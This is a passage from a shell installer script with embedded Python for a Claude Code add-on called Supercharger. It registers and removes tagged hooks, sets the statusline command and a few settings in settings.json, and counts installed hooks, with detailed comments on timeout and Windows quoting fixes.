        event, normalize_mcp_matcher(parts[1] if len(parts) > 1 else ''))
    command = parts[2] if len(parts) > 2 else ''
    flags = parts[3] if len(parts) > 3 else ''
    if_pattern = parts[4] if len(parts) > 4 else ''

    if event not in settings['hooks']:
        settings['hooks'][event] = []

    if command.startswith('prompt:'):
        inner = {'type': 'prompt', 'prompt': command[7:] + ' ' + tag}
    else:
        inner = {'type': 'command', 'command': command + ' ' + tag}

    flag_list = [f.strip() for f in flags.split(',') if f.strip()]
    if 'async' in flag_list:
        inner['async'] = True
    if 'asyncRewake' in flag_list:
        inner['asyncRewake'] = True
    # v2.26.8: cap every hook. Claude Code defaults command hooks to 600s, so one
    # wedged hook freezes a tool call for ten minutes with no indication why. Two
    # tiers: a BLOCKING hook stalls the user, so its cap is tight (measured hook
    # work is under 10ms; 15s is ample); an async hook stalls nobody and some run
    # long on purpose. Mirrored in tools/gen-plugin-hooks.sh - a test asserts the
    # two emitters agree.
    # v2.26.70: the 15s figure above was measured on macOS, where a hook forks in
    # ~2ms. Git Bash has no fork(): every python3/jq is a CreateProcess through
    # MSYS, commonly 200-500ms and worse with Defender scanning each launch. A
    # UserPromptSubmit hook making ~8 of them blows 15s honestly, and Claude Code
    # then DISCARDS its output — so the user loses the context injection as well as
    # the time. Reported from a real Windows desktop, 2026-08-06.
    #
    # Raising the cap does not make Windows fast; it stops a slow hook from also
    # being a silently dropped one. The fork count is the actual fix and is not a
    # one-line change.
    inner['timeout'] = 120 if ('async' in flag_list or 'asyncRewake' in flag_list) else (
        BLOCK_TIMEOUT if 'block' in flag_list else SYNC_TIMEOUT)
    if if_pattern:
        inner['if'] = if_pattern
    if 'block' in flag_list and os.environ.get('ONFAILURE') == '1':
        inner['onFailure'] = 'block'

    hook_entry = {'hooks': [inner]}
    if matcher:
        hook_entry['matcher'] = matcher

    settings['hooks'][event].append(hook_entry)

# v2.26.57: take the path from BASH, not from Python's expanduser.
#
# Measured on a windows-latest runner: under Git Bash, python3 is WINDOWS python,
# so expanduser('~') returns a C:\Users\name style path and os.path.join uses
# backslashes.
#
# This whole block is a DOUBLE-QUOTED bash string. Three characters must never
# appear in it: a backtick or a dollar-paren (bash executes them before python
# sees the source), and a double quote (it closes the string early).
#
# Both mistakes have now been made here. The example path above used to sit in
# backticks, so every install on every platform ran it and printed a
# command-not-found for C:Usersname -- reported by the first human Windows
# install, 2026-08-06. The first attempt to document that fix quoted the error
# text, which closed the string and produced an install with ZERO hooks and no
# statusline. Keep this comment plain.
# That string was written straight into settings.json as statusLine.command —
# a command Git Bash cannot execute, so the statusline silently never runs.
#
# Bash's $HOME is already POSIX there (/c/Users/name), which is why STATUSLINE_PATH
# is passed in. The rule: expanduser is fine for opening a file with Python, and
# wrong for building a string another program will execute. Only this one site
# did the latter — tools/mcp-custom.sh's uses are file I/O and are correct as-is.
#
# The plugin emitter needs no matching change: a plugin cannot set statusLine at
# all (tools/gen-plugin-hooks.sh:11), so there is no parity risk here.
statusline_path = os.environ.get('STATUSLINE_PATH', '')
if statusline_path and os.path.isfile(statusline_path):
    # refreshInterval: the harness re-runs the statusline only on events, which stop
    # while subagents run. Keep a value the user set.
    _prev = settings.get('statusLine')
    _ri = _prev.get('refreshInterval') if isinstance(_prev, dict) else None
    settings['statusLine'] = {
        'type': 'command',
        'command': statusline_path + ' ' + tag,
        'refreshInterval': _ri if _ri is not None else 3
    }

# Enable 1-hour prompt cache TTL (regressed to 5min in March 2026; restores 20-32% cost savings)
if 'env' not in settings:
    settings['env'] = {}
settings['env']['ENABLE_PROMPT_CACHING_1H'] = '1'

# Disable Co-Authored-By trailers in commits and PRs
if 'attribution' not in settings:
    settings['attribution'] = {'commit': '', 'pr': ''}

with open(settings_file, 'w') as f:
    json.dump(settings, f, indent=2)
" 2>&1

  local rc=$?
  # What was applied, so update.sh can tell when a changed Claude Code would give
  # another answer at the same Supercharger version.
  if [ "$rc" = 0 ]; then
    { mkdir -p "$HOME/.claude/supercharger" \
        && printf '%s\n' "$gates" > "$HOME/.claude/supercharger/.host-gates"; } 2>/dev/null \
      || echo "  WARNING: could not write ~/.claude/supercharger/.host-gates, so /sc-update cannot tell when a new Claude Code changes the guard hooks." >&2
  fi
  return "$rc"
}

remove_supercharger_hooks() {
  local settings_file="$HOME/.claude/settings.json"

  if [ ! -f "$settings_file" ]; then
    return 0
  fi

  SETTINGS_FILE="$settings_file" SUPERCHARGER_TAG="$SUPERCHARGER_TAG" python3 -c "
import json, os

settings_file = os.environ['SETTINGS_FILE']
tag = os.environ['SUPERCHARGER_TAG']

with open(settings_file, 'r') as f:
    settings = json.load(f)

if 'hooks' in settings:
    for event in list(settings['hooks'].keys()):
        kept = []
        for entry in settings['hooks'][event]:
            hs = entry.get('hooks', [])
            left = [h for h in hs if not (tag in h.get('command', '') or tag in h.get('prompt', ''))]
            if left or not hs:
                kept.append(dict(entry, hooks=left) if hs else entry)
        settings['hooks'][event] = kept
        if not settings['hooks'][event]:
            del settings['hooks'][event]
    if not settings['hooks']:
        del settings['hooks']

if 'statusLine' in settings:
    cmd = settings['statusLine'].get('command', '')
    if tag in cmd:
        del settings['statusLine']

# Remove attribution override (restore Claude default)
if 'attribution' in settings:
    attr = settings['attribution']
    if attr.get('commit') == '' and attr.get('pr') == '':
        del settings['attribution']

# Remove prompt cache TTL override
if settings.get('env', {}).get('ENABLE_PROMPT_CACHING_1H') == '1':
    del settings['env']['ENABLE_PROMPT_CACHING_1H']
    if not settings['env']:
        del settings['env']

with open(settings_file, 'w') as f:
    json.dump(settings, f, indent=2)
" 2>&1
}

count_installed_hooks() {
  local mode="$1"
  local has_developer="$2"
  # Count by generating the list — single source of truth
  local hooks_dir="$HOME/.claude/supercharger/hooks"
  local count
  # v2.6.42: awk emits exactly one number; `grep -c | || echo 0` doubled
  # output on zero matches and showed "0\n0 hooks installed" in install.sh.
  # v2.9.4: dedup by hook SCRIPT basename (tuple field 3), not registration
  # count — one hook registered on N events is still ONE installed hook. The
  # banner now matches the distinct-script count in docs/HOOKS.md instead of
  # overstating (a hook on 3 events used to count 3×). Portable awk: no
  # length(array) (BWK/macOS awk lacks it), count keys via a for-in loop.
  count=$(get_hooks_for_mode "$mode" "$has_developer" "$hooks_dir" \
    | awk -F'|' 'NF{ n=split($3,a,"/"); b=a[n]; if(b!="") seen[b]=1 } END{ c=0; for(k in seen) c++; print c+0 }')
  echo "$count"
}
